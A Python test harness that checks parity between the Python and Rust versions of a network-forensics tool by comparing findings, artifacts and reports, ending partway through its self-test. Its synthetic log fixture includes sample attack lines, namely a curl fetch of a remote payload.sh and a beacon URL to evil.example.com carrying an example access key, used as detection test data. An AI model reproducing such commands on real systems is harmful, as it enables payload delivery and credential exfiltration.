#!/usr/bin/env python3
"""Differential parity harness: Python ``python3 -m fnet`` vs Rust ``fnet-rs``.

The script runs both binaries on the tracked capture fixtures (plus a
synthetic text log fixture) with isolated ``FNET_HOME`` directories, then
compares their normalized JSON output, ``findings.json`` / ``report.txt``
layout, artifact names and exit codes.

Examples::

    python3 scripts/rust_parity.py --selftest
    python3 scripts/rust_parity.py --dry-run
    python3 scripts/rust_parity.py --python-only --fixtures tests/data
    python3 scripts/rust_parity.py --rust-bin rust/target/release/fnet-rs
    python3 scripts/rust_parity.py --fixtures tests/data/http_ntlm.pcap \\
        --features checkBox_10,checkBox_30,checkBox_39 --compare-report \\
        --json-out /tmp/parity.json

Exit codes: 0 = all selected cases passed, 1 = at least one DIFF/ERROR,
2 = configuration error, missing fixture or missing Rust binary.
"""
from __future__ import annotations

import argparse
import difflib
import glob
import hashlib
import json
import os
import re
import shlex
import shutil
import subprocess
import sys
import tempfile
import time
from collections import Counter
from dataclasses import dataclass
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

DEFAULT_RUST_BIN = ROOT / "rust" / "target" / "release" / "fnet-rs"
DEFAULT_FIXTURES = ROOT / "tests" / "data"
DEFAULT_PYTHON = "python3 -m fnet"

PCAP_SUFFIXES = frozenset({".pcap", ".pcapng", ".cap"})
LOG_SUFFIXES = frozenset({".log", ".jsonl", ".ndjson"})

UNSTABLE_FIELDS = ("seq", "id", "time")
EXCLUDED_ARTIFACT_NAMES = frozenset({
    "job.json", "findings.json", "findings.csv", "annotations.json",
})
EXCLUDED_ARTIFACT_PREFIX = "report."

BASE_FEATURES = ("checkBox_10", "checkBox_30")
FALLBACK_DEFAULTS = {
    "pcap": ["checkBox_10", "checkBox_30"],
    "log": ["checkBox_61", "checkBox_62", "checkBox_63", "checkBox_64",
            "checkBox_65"],
}

#: Curated extra features per fixture; the two defaults are always prepended.
FIXTURE_FEATURES: dict[str, tuple[str, ...]] = {
    "bluetooth.pcap": ("checkBox_21",),
    "dns_arp_icmp.pcap": ("checkBox_23", "checkBox_20", "checkBox_44"),
    "ftp_smtp_telnet.pcap": ("checkBox_27", "checkBox_19", "checkBox_28"),
    "http2_deep.pcap": ("protocols.http2",),
    "http_ntlm.pcap": ("checkBox_39", "checkBox_42", "webshell.decrypt"),
    "ldap_deep.pcap": ("checkBox_48",),
    "modbus_mqtt.pcap": ("checkBox_11", "checkBox_13"),
    "protocol_deep.pcap": ("checkBox_50", "checkBox_51", "checkBox_52"),
    "quic.pcap": ("checkBox_24",),
    "rdp.pcap": ("checkBox_47",),
    "redis_nonstandard.pcap": ("checkBox_52",),
    "smb2_deep.pcap": ("checkBox_49",),
    "tls_deep.pcap": ("checkBox_24",),
    "usb_kbd.pcap": ("checkBox_16",),
    "usb_mouse.pcap": ("checkBox_17",),
    "websocket.pcap": ("protocols.websocket",),
    "wifi_eapol.pcap": ("checkBox_18",),
}

#: Small representative captures that also get a broad ``--all`` pass.
DEFAULT_ALL_FIXTURES = "dns_arp_icmp.pcap,http_ntlm.pcap,ftp_smtp_telnet.pcap"
DEFAULT_LOG_FEATURES = "checkBox_61,checkBox_62,checkBox_63,checkBox_64"

_LEADING_TS_RE = re.compile(r"^\d{1,2}:\d{2}:\d{2}(?:[.,]\d+)?\s+")
_ISO_TS_RE = re.compile(
    r"\b\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}"
    r"(?:[.,]\d+)?(?:Z|[+-]\d{2}:?\d{2})?\b")


# ---------------------------------------------------------------------------
# Feature selection / fixtures
# ---------------------------------------------------------------------------
def _dedupe(items) -> list[str]:
    out: list[str] = []
    for item in items:
        text = str(item).strip()
        if text and text not in out:
            out.append(text)
    return out


def _registry_features():
    try:
        from fnet.features.registry import FEATURES
    except Exception:
        return None
    return FEATURES


def parse_feature_spec(spec: str, kind: str = "pcap") -> list[str]:
    """Resolve ``all`` / ``default`` / comma-separated checkbox or handler ids."""
    token = str(spec or "").strip()
    lowered = token.lower()
    if lowered in ("all", "default", "defaults", ""):
        features = _registry_features()
        if lowered == "all":
            if features is None:
                raise SystemExit(
                    "无法导入 fnet.features.registry，不能解析 --features all")
            return [feature.checkbox for feature in features]
        if features is not None:
            if lowered in ("default", "defaults", ""):
                if kind == "log":
                    return [feature.checkbox for feature in features
                            if feature.category == "log"]
                return [feature.checkbox for feature in features
                        if feature.default]
        return list(FALLBACK_DEFAULTS.get(kind, FALLBACK_DEFAULTS["pcap"]))
    return _dedupe(token.split(","))


def resolve_fixtures(spec: str) -> tuple[list[Path], list[Path], list[str]]:
    """Return ``(pcaps, logs, missing_tokens)`` from a dir / file / glob spec."""
    tokens = [token.strip() for token in str(spec or "").split(",")
              if token.strip()]
    if not tokens:
        tokens = [str(DEFAULT_FIXTURES)]
    pcaps: list[Path] = []
    logs: list[Path] = []
    missing: list[str] = []

    def add(path: Path) -> None:
        if not path.is_file():
            return
        suffix = path.suffix.lower()
        if suffix in PCAP_SUFFIXES:
            if path not in pcaps:
                pcaps.append(path)
        elif suffix in LOG_SUFFIXES:
            if path not in logs:
                logs.append(path)

    def scan_dir(directory: Path) -> None:
        for pattern in ("*.pcap", "*.pcapng", "*.log", "*.jsonl"):
            for path in sorted(directory.glob(pattern)):
                add(path)

    for token in tokens:
        candidate = Path(token).expanduser()
        if not candidate.is_absolute() and not candidate.exists():
            candidate = ROOT / token
        if any(ch in token for ch in "*?["):
            for match in sorted(glob.glob(str(candidate))):
                path = Path(match)
                if path.is_dir():
                    scan_dir(path)
                else:
                    add(path)
        elif candidate.is_dir():
            scan_dir(candidate)
        elif candidate.exists():
            add(candidate)
        else:
            missing.append(token)
    return sorted(pcaps), sorted(logs), missing


def synthetic_log_text() -> str:
    """Deterministic auth/ceph-like log used for the log-feature parity case."""
    lines = [
        "2026-01-15T09:00:01.123456+0000 ceph: 1 2026-01-15T09:00:01.123456+0000 mon.a 1 : cluster [INF] osd.0 10.0.0.5:6800/1234 pg 1.0 object flag-001.bin",
        "2026-01-15T09:00:02.234567+0000 ceph: 2 2026-01-15T09:00:02.234567+0000 client.admin 1 : cluster [WRN] auth: user bob failed to authenticate from 203.0.113.7",
        "2026-01-15 09:00:03 sshd[1201]: Accepted password for alice from 192.168.10.20 port 51022 ssh2",
        "2026-01-15 09:00:04 sshd[1202]: Failed password for invalid user admin from 203.0.113.7 port 40001 ssh2",
        "2026-01-15 09:00:05 sshd[1203]: Failed password for root from 203.0.113.7 port 40002 ssh2",
        "2026-01-15 09:00:06 sshd[1204]: Accepted publickey for deploy from 10.0.0.15 port 42000 ssh2",
        "2026-01-15 09:00:07 sshd[1205]: Failed password for invalid user test from 198.51.100.23 port 40003 ssh2",
        "2026-01-15 09:00:08 web01 kernel: audit: type=1400 cmd=curl http://198.51.100.9/payload.sh user=deploy",
        '2026-01-15 09:00:09 nginx: 10.0.0.9 - - [15/Jan/2026:09:00:09 +0000] "GET /login?token=flag%7Blog_parity%7D HTTP/1.1" 200 512 "-" "curl/8.0"',
        "2026-01-15 09:00:10 app: login ok user=alice email=alice@example.com token=flag{log_parity}",
        "2026-01-15 09:00:11 app: password=hunter2 user=bob host=web01 md5=d41d8cd98f00b204e9800998ecf8427e",
        "2026-01-15 09:00:12 app: url=https://evil.example.com/beacon?key=AKIAIOSFODNN7EXAMPLE",
    ]
    for index in range(13, 61):
        ip = f"203.0.113.{(index % 20) + 1}"
        user = ("admin", "root", "guest", "test", "alice")[index % 5]
        lines.append(
            f"2026-01-15 09:{index // 60:02d}:{index % 60:02d} "
            f"sshd[{2000 + index}]: Failed password for {user} "
            f"from {ip} port {40000 + index} ssh2")
    return "\n".join(lines) + "\n"


@dataclass
class Case:
    name: str
    input_path: Path
    kind: str
    features: list[str]
    group: str = "curated"


def build_cases(args, pcaps: list[Path], logs: list[Path],
                work_root: Path) -> list[Case]:
    cases: list[Case] = []
    log_features = parse_feature_spec(args.log_features, "log")

    explicit_log: Path | None = None
    if args.log_fixture:
        candidate = Path(args.log_fixture).expanduser()
        if not candidate.is_absolute() and not candidate.exists():
            candidate = ROOT / args.log_fixture
        if not candidate.is_file():
            raise SystemExit(f"日志夹具不存在: {args.log_fixture}")
        explicit_log = candidate

    if args.features:
        for path in pcaps:
            cases.append(Case(path.name, path, "pcap",
                              parse_feature_spec(args.features, "pcap"),
                              "custom"))
        log_sources = list(logs)
        if explicit_log is not None:
            log_sources.append(explicit_log)
    else:
        for path in pcaps:
            extras = FIXTURE_FEATURES.get(path.name, ())
            features = _dedupe([*BASE_FEATURES, *extras])
            cases.append(Case(path.name, path, "pcap", features, "curated"))
        if not args.no_all_pass:
            all_features = parse_feature_spec("all", "pcap")
            by_name = {path.name: path for path in pcaps}
            for name in [item.strip() for item in
                         str(args.all_fixtures).split(",") if item.strip()]:
                path = by_name.get(name)
                if path is None:
                    continue
                cases.append(Case(f"{path.name} [all]", path, "pcap",
                                  list(all_features), "all"))
        log_sources = list(logs)
        if explicit_log is not None:
            log_sources.append(explicit_log)
        elif not args.no_log_fixture:
            synthetic = work_root / "synthetic_auth.log"
            synthetic.write_text(synthetic_log_text(), encoding="utf-8")
            log_sources.append(synthetic)

    seen: set[Path] = set()
    for path in log_sources:
        resolved = path.resolve()
        if resolved in seen:
            continue
        seen.add(resolved)
        cases.append(Case(path.name, path, "log", list(log_features), "log"))
    return cases


# ---------------------------------------------------------------------------
# Normalization helpers
# ---------------------------------------------------------------------------
def canonical_json(value) -> str:
    return json.dumps(value, ensure_ascii=False, sort_keys=True,
                      separators=(",", ":"), default=str)


def finding_sort_key(item: dict):
    def text(key: str) -> str:
        value = item.get(key)
        return "" if value is None else str(value)

    return (text("kind"), text("frame"), text("summary"), text("detail"),
            canonical_json(item))


def normalize_findings(records) -> list[dict]:
    """Drop unstable fields, sort by (kind, frame, summary, detail)."""
    normalized: list[dict] = []
    for item in records or []:
        if not isinstance(item, dict):
            continue
        clean = {key: value for key, value in item.items()
                 if key not in UNSTABLE_FIELDS}
        normalized.append(clean)
    normalized.sort(key=finding_sort_key)
    return normalized


def normalize_kinds(value) -> dict:
    if not isinstance(value, dict):
        return {}
    out: dict[str, object] = {}
    for key, raw in value.items():
        try:
            count = int(raw)
        except (TypeError, ValueError):
            out[str(key)] = raw
            continue
        if count:
            out[str(key)] = count
    return dict(sorted(out.items()))


def collect_artifacts(output_dir: Path) -> list[str]:
    """Relative names of deliverables, excluding report/findings metadata."""
    items: list[str] = []
    if not output_dir.is_dir():
        return items
    for path in sorted(output_dir.rglob("*")):
        if not path.is_file():
            continue
        base = path.name
        if base in EXCLUDED_ARTIFACT_NAMES or base.startswith(
                EXCLUDED_ARTIFACT_PREFIX):
            continue
        items.append(path.relative_to(output_dir).as_posix())
    return sorted(items)


def normalize_report_lines(text: str, *, job_id: str = "",
                           output_dir: Path | None = None,
                           home: Path | None = None) -> list[str]:
    """Strip the report header, timestamps, job id and temp paths."""
    raw_lines = str(text or "").replace("\r\n", "\n").replace("\r", "\n").split("\n")
    separators = [index for index, line in enumerate(raw_lines)
                  if line.strip() and set(line.strip()) == {"="}]
    if len(separators) >= 2:
        raw_lines = raw_lines[separators[1] + 1:]
    elif separators:
        raw_lines = raw_lines[separators[0] + 1:]

    replacements: list[tuple[str, str]] = []
    if output_dir is not None:
        for variant in {str(output_dir), os.path.realpath(str(output_dir))}:
            if variant:
                replacements.append((variant, "<OUT>"))
    if home is not None:
        for variant in {str(home), os.path.realpath(str(home))}:
            if variant:
                replacements.append((variant, "<HOME>"))
    if job_id:
        replacements.append((str(job_id), "<JOB>"))
    replacements.sort(key=lambda item: len(item[0]), reverse=True)

    lines: list[str] = []
    for raw in raw_lines:
        line = raw.strip()
        if not line:
            continue
        for old, new in replacements:
            line = line.replace(old, new)
        line = _LEADING_TS_RE.sub("", line)
        line = _ISO_TS_RE.sub("<TS>", line)
        lines.append(line)
    return lines


def parse_json_payload(text: str) -> tuple[dict | None, str]:
    text = str(text or "").strip()
    if not text:
        return None, "empty stdout"
    try:
        data = json.loads(text)
    except json.JSONDecodeError as exc:
        index = text.find("{")
        if index >= 0:
            try:
                data, _end = json.JSONDecoder().raw_decode(text[index:])
            except json.JSONDecodeError:
                return None, f"invalid JSON: {exc}"
        else:
            return None, f"invalid JSON: {exc}"
    if not isinstance(data, dict):
        return None, f"JSON is not an object ({type(data).__name__})"
    return data, ""


# ---------------------------------------------------------------------------
# Subprocess runner
# ---------------------------------------------------------------------------
def build_command(tool: str, input_path: Path, features: list[str],
                  python_cmd: list[str], rust_bin: Path) -> list[str]:
    base = (list(python_cmd) if tool == "python"
            else [str(rust_bin)])
    return [*base, "-C", str(input_path),
            "--features", ",".join(features), "--json"]


def _as_text(value) -> str:
    if value is None:
        return ""
    if isinstance(value, bytes):
        return value.decode("utf-8", "replace")
    return str(value)


def discover_output_dir(payload: dict | None, home: Path) -> Path | None:
    if isinstance(payload, dict):
        job = payload.get("job")
        if isinstance(job, dict):
            output = job.get("output_dir")
            if output:
                candidate = Path(str(output))
                if candidate.is_dir():
                    return candidate
            job_id = job.get("id") or job.get("job_id")
            if job_id:
                candidate = home / "cache" / "jobs" / str(job_id)
                if candidate.is_dir():
                    return candidate
        for key in ("output_dir", "job_dir"):
            output = payload.get(key)
            if output:
                candidate = Path(str(output))
                if candidate.is_dir():
                    return candidate
    jobs_root = home / "cache" / "jobs"
    if jobs_root.is_dir():
        dirs = [path for path in jobs_root.iterdir() if path.is_dir()]
        if dirs:
            dirs.sort(key=lambda path: path.stat().st_mtime, reverse=True)
            return dirs[0]
    return None


def run_side(tool: str, cmd: list[str], work_root: Path, timeout: float,
             max_findings: int) -> dict:
    started = time.perf_counter()
    home = Path(tempfile.mkdtemp(prefix=f"home-{tool}-", dir=str(work_root)))
    result: dict = {
        "tool": tool,
        "cmd": cmd,
        "exit_code": None,
        "ok": None,
        "payload_count": None,
        "findings": [],
        "findings_count": 0,
        "findings_truncated": False,
        "findings_sha256": "",
        "kinds": {},
        "artifacts": [],
        "output_dir_found": False,
        "findings_json_present": False,
        "report_present": False,
        "report_lines": None,
        "seconds": 0.0,
        "timed_out": False,
        "parse_error": "",
        "error": "",
        "stderr_tail": "",
        "stdout_tail": "",
    }
    try:
        env = os.environ.copy()
        env["FNET_HOME"] = str(home)
        try:
            proc = subprocess.run(
                cmd, cwd=str(ROOT), env=env, capture_output=True, text=True,
                encoding="utf-8", errors="replace",
                timeout=timeout if timeout and timeout > 0 else None)
            exit_code = proc.returncode
            stdout = proc.stdout or ""
            stderr = proc.stderr or ""
        except subprocess.TimeoutExpired as exc:
            result["timed_out"] = True
            exit_code = None
            stdout = _as_text(exc.stdout)
            stderr = _as_text(exc.stderr)
            result["error"] = f"timeout after {timeout}s"
        except OSError as exc:
            exit_code = None
            stdout = ""
            stderr = ""
            result["error"] = f"failed to launch: {exc}"
        result["seconds"] = round(time.perf_counter() - started, 3)
        result["exit_code"] = exit_code
        result["stderr_tail"] = stderr[-1200:]
        result["stdout_tail"] = stdout[-1200:]

        payload, parse_error = parse_json_payload(stdout)
        result["parse_error"] = parse_error
        if payload is not None:
            result["ok"] = payload.get("ok")
            count = payload.get("count")
            if isinstance(count, int):
                result["payload_count"] = count
            raw_findings = payload.get("findings")
            if not isinstance(raw_findings, list):
                raw_findings = []
            normalized = normalize_findings(raw_findings)
            if max_findings and len(normalized) > max_findings:
                normalized = normalized[:max_findings]
                result["findings_truncated"] = True
            result["findings"] = normalized
            result["findings_count"] = len(normalized)
            result["findings_sha256"] = hashlib.sha256(
                canonical_json(normalized).encode("utf-8")).hexdigest()[:16]
            result["kinds"] = normalize_kinds(payload.get("kinds"))

            output_dir = discover_output_dir(payload, home)
            if output_dir is not None:
                result["output_dir_found"] = True
                result["artifacts"] = collect_artifacts(output_dir)
                result["findings_json_present"] = (
                    output_dir / "findings.json").is_file()
                report_path = output_dir / "report.txt"
                result["report_present"] = report_path.is_file()
                if report_path.is_file():
                    try:
                        report_text = report_path.read_text(
                            encoding="utf-8", errors="replace")
                    except OSError:
                        report_text = ""
                    job = payload.get("job")
                    job_id = ""
                    if isinstance(job, dict):
                        job_id = str(job.get("id") or job.get("job_id") or "")
                    result["report_lines"] = normalize_report_lines(
                        report_text, job_id=job_id,
                        output_dir=output_dir, home=home)
    finally:
        shutil.rmtree(home, ignore_errors=True)
    return result


# ---------------------------------------------------------------------------
# Comparison
# ---------------------------------------------------------------------------
def _clip(text: str, limit: int = 600) -> str:
    text = str(text)
    return text if len(text) <= limit else text[:limit] + "…"


def compare_sides(py: dict, rs: dict, compare_report: bool = False,
                  max_diffs: int = 5) -> list[dict]:
    diffs: list[dict] = []

    def add(kind: str, detail: str) -> None:
        diffs.append({"type": kind, "detail": _clip(detail)})

    if py.get("exit_code") != rs.get("exit_code"):
        add("exit_code", f"python={py.get('exit_code')} rust={rs.get('exit_code')}")
    if py.get("ok") != rs.get("ok"):
        add("ok", f"python={py.get('ok')!r} rust={rs.get('ok')!r}")
    if py.get("payload_count") != rs.get("payload_count"):
        add("count",
            f"python={py.get('payload_count')} rust={rs.get('payload_count')}")

    py_counter = Counter(canonical_json(item) for item in py.get("findings") or [])
    rs_counter = Counter(canonical_json(item) for item in rs.get("findings") or [])
    only_py = py_counter - rs_counter
    only_rs = rs_counter - py_counter
    for text, count in sorted(only_py.items()):
        prefix = f"x{count} " if count > 1 else ""
        add("finding_only_python", prefix + text)
    for text, count in sorted(only_rs.items()):
        prefix = f"x{count} " if count > 1 else ""
        add("finding_only_rust", prefix + text)

    if py.get("kinds") != rs.get("kinds"):
        add("kinds", f"python={canonical_json(py.get('kinds'))} "
                     f"rust={canonical_json(rs.get('kinds'))}")

    py_artifacts = set(py.get("artifacts") or [])
    rs_artifacts = set(rs.get("artifacts") or [])
    if py_artifacts != rs_artifacts:
        for name in sorted(py_artifacts - rs_artifacts):
            add("artifact_only_python", name)
        for name in sorted(rs_artifacts - py_artifacts):
            add("artifact_only_rust", name)

    if py.get("output_dir_found") != rs.get("output_dir_found"):
        add("output_dir",
            f"found: python={py.get('output_dir_found')} "
            f"rust={rs.get('output_dir_found')}")
    for key in ("findings_json_present", "report_present"):
        if py.get(key) != rs.get(key):
            add("file_presence",
                f"{key}: python={py.get(key)} rust={rs.get(key)}")

    if compare_report:
        py_lines = py.get("report_lines")
        rs_lines = rs.get("report_lines")
        if py_lines is None or rs_lines is None:
            if (py_lines is None) != (rs_lines is None):
                add("report",
                    f"report.txt available: python={py_lines is not None} "
                    f"rust={rs_lines is not None}")
        elif py_lines != rs_lines:
            diff_lines = list(difflib.unified_diff(
                py_lines, rs_lines, fromfile="python", tofile="rust",
                lineterm="", n=1))
            cap = max(1, max_diffs * 4)
            for line in diff_lines[:cap]:
                add("report", line)
            if len(diff_lines) > cap:
                add("report", f"... ({len(diff_lines)} diff lines total)")
    return diffs


def public_side(side: dict | None) -> dict | None:
    if side is None:
        return None
    return {
        "exit_code": side.get("exit_code"),
        "ok": side.get("ok"),
        "count": side.get("payload_count"),
        "findings_count": side.get("findings_count"),
        "findings_truncated": side.get("findings_truncated"),
        "findings_sha256": side.get("findings_sha256"),
        "kinds": side.get("kinds"),
        "artifacts": side.get("artifacts"),
        "output_dir_found": side.get("output_dir_found"),
        "findings_json_present": side.get("findings_json_present"),
        "report_present": side.get("report_present"),
        "seconds": side.get("seconds"),
        "timed_out": side.get("timed_out"),
        "parse_error": side.get("parse_error"),
        "error": side.get("error"),
        "stderr_tail": side.get("stderr_tail") if (
            side.get("error") or side.get("parse_error")) else "",
    }


# ---------------------------------------------------------------------------
# Case execution
# ---------------------------------------------------------------------------
def evaluate_case(case: Case, args, python_cmd: list[str],
                  rust_bin: Path | None, work_root: Path,
                  verbose: bool = False) -> dict:
    mode = args.mode
    py_result = None
    rs_result = None
    diffs: list[dict] = []
    status = "PASS"
    note = ""

    def run(tool: str) -> dict:
        if tool == "python":
            cmd = build_command("python", case.input_path, case.features,
                                python_cmd, DEFAULT_RUST_BIN)
        else:
            assert rust_bin is not None
            cmd = build_command("rust", case.input_path, case.features,
                                python_cmd, rust_bin)
        if verbose:
            print(f"[parity]   $ {' '.join(cmd)}", file=sys.stderr, flush=True)
        return run_side(tool, cmd, work_root, args.timeout,
                        args.max_findings)

    if mode in ("both", "python-only"):
        py_result = run("python")
    if mode in ("both", "rust-only"):
        rs_result = run("rust")

    if mode in ("python-only", "rust-only"):
        side = py_result if mode == "python-only" else rs_result
        assert side is not None
        if side.get("error") or side.get("timed_out"):
            status = "ERROR"
            diffs.append({"type": "run_error",
                          "detail": _clip(side.get("error") or "timeout")})
        elif side.get("exit_code") != 0:
            status = "ERROR"
            diffs.append({"type": "exit_code",
                          "detail": f"exit_code={side.get('exit_code')} "
                                    f"stderr={_clip(side.get('stderr_tail') or '', 300)}"})
        elif side.get("parse_error"):
            status = "ERROR"
            diffs.append({"type": "json",
                          "detail": _clip(side.get("parse_error"))})
        elif side.get("ok") is False:
            status = "ERROR"
            diffs.append({"type": "ok", "detail": "payload ok=false"})
        else:
            status = "PASS"
    else:
        assert py_result is not None and rs_result is not None
        fatal = []
        for name, side in (("python", py_result), ("rust", rs_result)):
            if side.get("error") or side.get("timed_out"):
                fatal.append(f"{name}: {side.get('error') or 'timeout'}")
        if fatal:
            status = "ERROR"
            for item in fatal:
                diffs.append({"type": "run_error", "detail": _clip(item)})
        elif py_result.get("parse_error") and rs_result.get("parse_error"):
            same_failure = (
                py_result.get("exit_code") not in (0, None)
                and py_result.get("exit_code") == rs_result.get("exit_code")
                and _normalize_stderr(py_result.get("stderr_tail", ""))
                == _normalize_stderr(rs_result.get("stderr_tail", "")))
            if same_failure:
                status = "PASS"
                note = "both sides failed with identical exit code/stderr"
            else:
                status = "ERROR"
                diffs.append({"type": "json",
                              "detail": f"python: {py_result.get('parse_error')}; "
                                        f"rust: {rs_result.get('parse_error')}"})
        elif py_result.get("parse_error") or rs_result.get("parse_error"):
            status = "ERROR"
            for name, side in (("python", py_result), ("rust", rs_result)):
                if side.get("parse_error"):
                    diffs.append({
                        "type": "json",
                        "detail": f"{name}: {side.get('parse_error')} "
                                  f"(exit={side.get('exit_code')}, "
                                  f"stderr={_clip(side.get('stderr_tail') or '', 300)})",
                    })
        else:
            diffs = compare_sides(py_result, rs_result,
                                  compare_report=args.compare_report,
                                  max_diffs=args.max_diffs)
            status = "PASS" if not diffs else "DIFF"

    if py_result is not None and py_result.get("findings_truncated"):
        note = (note + "; " if note else "") + \
            f"python findings capped at {args.max_findings}"
    if rs_result is not None and rs_result.get("findings_truncated"):
        note = (note + "; " if note else "") + \
            f"rust findings capped at {args.max_findings}"

    return {
        "name": case.name,
        "input": str(case.input_path),
        "kind": case.kind,
        "group": case.group,
        "features": list(case.features),
        "status": status,
        "note": note,
        "diffs_total": len(diffs),
        "diffs": diffs[:max(1, args.max_diffs)] if args.max_diffs else diffs,
        "python": public_side(py_result),
        "rust": public_side(rs_result),
        "seconds": {
            "python": py_result.get("seconds") if py_result else None,
            "rust": rs_result.get("seconds") if rs_result else None,
        },
        "_py": py_result,
        "_rs": rs_result,
        "_diffs_all": diffs,
    }


def _normalize_stderr(text: str) -> str:
    return "\n".join(line.strip() for line in str(text or "").splitlines()
                     if line.strip())


# ---------------------------------------------------------------------------
# Output
# ---------------------------------------------------------------------------
def _fmt_seconds(value) -> str:
    if value is None:
        return "—"
    try:
        value = float(value)
    except (TypeError, ValueError):
        return "—"
    if value < 1:
        return f"{value * 1000:.0f}ms"
    return f"{value:.2f}s"


def render_table(results: list[dict], mode: str) -> str:
    headers = ["STATUS", "CASE", "FEAT", "PY_FIND", "RS_FIND",
               "PY_S", "RS_S", "DIFFS"]
    rows: list[list[str]] = []
    for item in results:
        py = item.get("python")
        rs = item.get("rust")
        rows.append([
            item["status"],
            item["name"],
            str(len(item["features"])),
            str(py["findings_count"]) if py and py.get("findings_count") is not None else "—",
            str(rs["findings_count"]) if rs and rs.get("findings_count") is not None else "—",
            _fmt_seconds(item["seconds"].get("python")),
            _fmt_seconds(item["seconds"].get("rust")),
            str(item["diffs_total"]),
        ])
    widths = [len(head) for head in headers]
    for row in rows:
        for index, cell in enumerate(row):
            widths[index] = max(widths[index], len(cell))
    lines = []
    fmt = "  ".join(f"{{:<{width}}}" for width in widths)
    lines.append(fmt.format(*headers).rstrip())
    lines.append("  ".join("-" * width for width in widths))
    for row in rows:
        lines.append(fmt.format(*row).rstrip())
    return "\n".join(lines)


def render_case_details(results: list[dict], max_diffs: int,
                        verbose: bool = False) -> list[str]:
    lines: list[str] = []
    for item in results:
        if item["status"] == "PASS":
            continue
        lines.append(f"[{item['status']}] {item['name']}")
        lines.append(f"  features: {','.join(item['features'])}")
        if item.get("note"):
            lines.append(f"  note: {item['note']}")
        for diff in item["diffs"][:max_diffs]:
            lines.append(f"  - [{diff['type']}] {diff['detail']}")
        if item["diffs_total"] > len(item["diffs"][:max_diffs]):
            lines.append(f"  ... 共 {item['diffs_total']} 条差异，仅显示前 "
                         f"{min(max_diffs, len(item['diffs']))} 条")
        if verbose:
            for name in ("python", "rust"):
                side = item.get(name)
                if not side:
                    continue
                lines.append(
                    f"  {name}: exit={side.get('exit_code')} ok={side.get('ok')} "
                    f"count={side.get('count')} sha={side.get('findings_sha256')} "
                    f"artifacts={len(side.get('artifacts') or [])} "
                    f"out_dir={side.get('output_dir_found')} "
                    f"findings_json={side.get('findings_json_present')} "
                    f"report={side.get('report_present')}")
                if side.get("stderr_tail") and item["status"] == "ERROR":
                    lines.append("    stderr: " + side["stderr_tail"][-300:].replace("\n", " | "))
    return lines


def write_json_summary(path: str, payload: dict) -> None:
    out = Path(path)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(json.dumps(payload, ensure_ascii=False, indent=2,
                              default=str) + "\n", encoding="utf-8")


# ---------------------------------------------------------------------------
# Selftest
# ---------------------------------------------------------------------------
def _fake_side(**overrides) -> dict:
    side = {
        "tool": "python",
        "exit_code": 0,
        "ok": True,
        "payload_count": 1,
        "findings": normalize_findings([{
            "kind": "flag", "level": "good", "frame": "1",
            "summary": "flag{x}", "detail": "d", "capture": "",
            "feature": "f", "checkbox": "checkBox_10",
        }]),
        "findings_count": 1,
        "findings_truncated": False,
        "findings_sha256": "abc",
        "kinds": {"flag": 1},
        "artifacts": ["out.bin"],
        "output_dir_found": True,
        "findings_json_present": True,
        "report_present": True,
        "report_lines": ["开始", "完成"],
        "seconds": 1.0,
        "timed_out": False,
        "parse_error": "",
        "error": "",
        "stderr_tail": "",
    }
    side.update(overrides)
    return side


def selftest() -> int:
    checks = 0

    def check(condition, message: str) -> None:
        nonlocal checks
        checks += 1
        if not condition:
            raise AssertionError(message)

    # 1. Findings normalization ignores seq/id/time and input order.
    left = normalize_findings([
        {"kind": "flag", "frame": "2", "summary": "s", "detail": "d",
         "level": "good", "seq": 1, "id": "f00001", "time": "10:00:00"},
        {"kind": "other", "frame": "1", "summary": "x", "detail": "y",
         "level": "info", "seq": 2, "id": "f00002", "time": "10:00:01"},
    ])
    right = normalize_findings([
        {"kind": "other", "frame": "1", "summary": "x", "detail": "y",
         "level": "info", "seq": 9, "id": "f00009", "time": "23:59:59"},
        {"kind": "flag", "frame": "2", "summary": "s", "detail": "d",
         "level": "good", "seq": 8, "id": "f00008", "time": "23:59:58"},
    ])
    check(left == right, "normalization should ignore seq/id/time/order")
    check(all("seq" not in item and "id" not in item and "time" not in item
              for item in left), "unstable fields must be dropped")

    # 2. Stable fields (extra/level) still distinguish findings.
    changed = normalize_findings([
        {"kind": "other", "frame": "1", "summary": "x", "detail": "y",
         "level": "info", "extra": {"a": "1"}},
    ])
    base = normalize_findings([
        {"kind": "other", "frame": "1", "summary": "x", "detail": "y",
         "level": "info"},
    ])
    check(changed != base, "extra differences must be detected")

    # 3. Duplicate findings are compared as a multiset.
    dup_a = normalize_findings([{"kind": "other", "summary": "x"},
                                {"kind": "other", "summary": "x"}])
    dup_b = normalize_findings([{"kind": "other", "summary": "x"}])
    diffs = compare_sides(_fake_side(findings=dup_a, findings_count=2,
                                     kinds={"other": 2}),
                          _fake_side(findings=dup_b, findings_count=1,
                                     kinds={"other": 1}),
                          compare_report=False, max_diffs=5)
    types = {item["type"] for item in diffs}
    check("finding_only_python" in types and "kinds" in types,
          "multiset/kinds differences must be reported")

    # 4. Identical synthetic sides compare cleanly.
    check(compare_sides(_fake_side(), _fake_side(), compare_report=True) == [],
          "identical sides should have no diffs")

    # 5. Exit code and artifact differences.
    diffs = compare_sides(_fake_side(), _fake_side(exit_code=1),
                          compare_report=False)
    check(any(item["type"] == "exit_code" for item in diffs),
          "exit code mismatch must be reported")
    diffs = compare_sides(
        _fake_side(artifacts=["a.bin", "b.bin"]),
        _fake_side(artifacts=["a.bin", "c.bin"]), compare_report=False)
    types = {item["type"] for item in diffs}
    check("artifact_only_python" in types and "artifact_only_rust" in types,
          "artifact set differences must be reported")

    # 6. Kinds normalization drops zero counts.
    check(normalize_kinds({"dns": 2, "flag": 0}) == {"dns": 2},
          "zero kinds should be dropped")
    check(normalize_kinds(None) == {}, "None kinds should normalize to {}")

    # 7. Artifact filename exclusions.
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp)
        for name in ("job.json", "findings.json", "findings.csv",
                     "annotations.json", "report.txt", "report.md",
                     "report.html", "log_summary.csv", "out.bin"):
            (root / name).write_text("x", encoding="utf-8")
        (root / "sub").mkdir()
        (root / "sub" / "clip.pcapng").write_text("x", encoding="utf-8")
        check(collect_artifacts(root) == ["log_summary.csv", "out.bin",
                                          "sub/clip.pcapng"],
              "artifact exclusions should drop only report/findings metadata")

    # 8. Report normalization strips header/timestamps/job id/temp paths.
    report_py = (
        "Fnet 分析报告\n"
        "============================================================\n"
